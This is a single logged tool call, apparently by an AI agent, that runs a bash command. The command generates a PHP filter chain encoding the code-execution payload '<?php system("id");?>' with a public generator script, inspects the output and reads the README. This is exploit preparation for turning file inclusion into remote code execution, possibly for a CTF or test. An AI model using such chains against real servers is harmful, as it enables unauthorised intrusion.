# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"cd /tmp/pfcg \u0026\u0026 python3 php_filter_chain_generator.py --chain '\u003c?php system(\"id\");?\u003e' 2\u003e/dev/null | head -c 600 | cat -A | head -20; echo; echo '=== count lines ==='; python3 php_filter_chain_generator.py --chain '\u003c?php system(\"id\");?\u003e' 2\u003e/dev/null | awk '{print NR\": \"length($0)}' | head -5; echo '=== readme ==='; head -40 /tmp/pfcg/README.md","timeout":60},"identifier":"inspect_synacktiv_output"}
```

